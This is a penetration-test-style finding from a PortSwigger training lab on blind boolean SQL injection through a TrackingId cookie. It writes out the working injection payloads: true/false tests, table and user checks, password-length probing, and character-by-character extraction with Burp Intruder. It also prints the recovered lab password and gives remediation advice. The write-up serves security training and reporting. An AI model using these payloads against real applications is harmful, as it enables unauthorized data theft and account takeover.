# SQLI-011: Blind SQL injection with conditional responses

**Author:** Badal Singh
**Date:** 24/12/2026
**Environment:** PortSwigger Web Security Academy (intentionally vulnerable training environment)
**Lab:** Blind SQL injection with conditional responses

| Field | Value |
| ----- | ----- |
| Ref ID | SQLI-011 |
| Risk | High |
| Likelihood / exploitability | High. Unauthenticated, no special access, automatable via Burp Intruder, no filtering observed |
| CVSS 3.1 | 7.5, `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Affected asset | `GET /` on the shop application (`TrackingId` cookie) |
| WSTG | WSTG-INPV-05, Testing for SQL Injection (v4.2, section 4.7.5) |
| Other references | CWE-89, CWE-312 (Cleartext Storage of Sensitive Information), OWASP Top 10 A05:2025 (Injection) |

## Description

The `TrackingId` cookie is concatenated directly into a SQL query without parameterization. Unlike the earlier findings in this report, the application's response does not reflect any query output: the only observable difference between a true and a false condition is whether the `Welcome back!` message appears on the page. This is a classic blind (boolean-based) SQL injection: no data is returned directly, but a true/false oracle is enough to extract data one bit of information at a time.

The underlying query is most likely of this form:

```sql
SELECT TrackingId FROM tracking WHERE TrackingId = '<cookie>'
```

## Steps to reproduce

1. Intercept a request to the front page and confirm the baseline: appending a condition that is always true, `TrackingId=xyz' AND '1'='1`, renders with the `Welcome back!` message present.
2. Appending a condition that is always false, `TrackingId=xyz' AND '1'='2`, renders without the `Welcome back!` message. This confirms a boolean oracle exists on this cookie. See Figures 1 and 2.
3. Confirm the existence of a `users` table: `TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a` returns `Welcome back!`, i.e. true. See Figure 3.
4. Confirm the existence of an `administrator` user: `TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a` returns true.
5. Determine the password length by incrementing a `LENGTH(password)>N` condition until it flips from true to false:
   `TrackingId=xyz' AND (SELECT LENGTH(password) FROM users WHERE username='administrator')>N-- -`
   The condition held true up to `N=19` and turned false at `N=20`, confirming a 20-character password.
6. Extract the password one character at a time using Burp Intruder, with a cluster bomb/character-position attack against the payload:
   `TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- -`
   with the position (`1`) and the test character (`'a'`) as Intruder payload positions, and the `Welcome back!` string set as the grep-match condition to flag true responses automatically.
7. Repeating across all 20 character positions recovered the full administrator password: `11mxysk8v1wlibvubujf`.

## Impact

An unauthenticated attacker can use this blind boolean oracle to extract arbitrary data from the database one character at a time, without ever seeing query output directly reflected in the response. Demonstrated here, this recovers the `administrator` account's password in full, which would allow an attacker to log in as the highest-privilege user. The risk is rated High, consistent with the equivalent extraction findings in SQLI-009 and SQLI-010, since the eventual impact (full credential disclosure for a privileged account) is the same; only the extraction technique differs. Login with the recovered credentials was not attempted as part of this finding.

The same secondary issue observed in prior findings applies here: passwords are stored in cleartext rather than hashed (recoverable character-by-character via a boolean oracle), compounding the severity of this finding independently of the injection vulnerability itself.

Blind injection of this kind is also notably harder to detect than the earlier UNION-based findings, since it produces no error messages and no visibly anomalous output — only a single reused UI element toggling on and off — and is easy to automate at scale with a tool such as Burp Intruder, as demonstrated here.

## Evidence

![Figure 1: Request with an always-true condition appended to TrackingId, response rendering the Welcome back! message (session cookie redacted)](evidence/sqli-lab11-true.png)

*Figure 1: Request with `TrackingId=...' AND '1'='1`, confirming the true-condition baseline via the `Welcome back!` message. Session cookie redacted.*

![Figure 2: Request with an always-false condition appended to TrackingId, response rendering without the Welcome back! message (session cookie redacted)](evidence/sqli-lab11-false.png)

*Figure 2: Request with `TrackingId=...' AND '1'='2`, confirming the false-condition baseline — the `Welcome back!` message is absent. Session cookie redacted.*

![Figure 3: Request confirming existence of the users table via a subquery condition, response rendering the Welcome back! message (session cookie redacted)](evidence/sqli-lab11-extraction.png)

*Figure 3: Request with `TrackingId=...' AND (SELECT 'a' FROM users LIMIT 1)='a`, confirming the existence of the `users` table via a true response. Session cookie redacted.*

## Remediation

- **Primary fix:** use parameterized queries (prepared statements) for all database access, so user input cannot alter the query's logical structure, blind or otherwise.
- **Defense in depth:**
  - Apply least-privilege database accounts: the application's database user should not have read access to tables it does not need at runtime.
  - Store passwords using a modern salted hash (e.g. bcrypt, scrypt, or Argon2), never in cleartext — this limits the damage of extraction even if an injection point is later found.
  - Rate-limit and monitor for high volumes of near-identical requests differing only in cookie value, which is characteristic of automated blind SQLi extraction (e.g. via Burp Intruder or sqlmap).
  - Enforce password rotation and forced re-authentication for all affected accounts if this exposure is confirmed in a live environment.

## Additional resources

- OWASP WSTG: Testing for SQL Injection (WSTG-INPV-05)
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command
- CWE-312: Cleartext Storage of Sensitive Information
- PortSwigger Web Security Academy: SQL injection

## Raw request

Session cookie redacted.

```http
GET /filter?category=Gifts HTTP/2
Host: 0aa80080032e095c81736c6f00d600f0.web-security-academy.net
Cookie: TrackingId=J7zPBdgL4pZUj7kU' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'-- -; session=[REDACTED]
Referer: https://0aa80080032e095c81736c6f00d600f0.web-security-academy.net/filter?category=Gifts
```
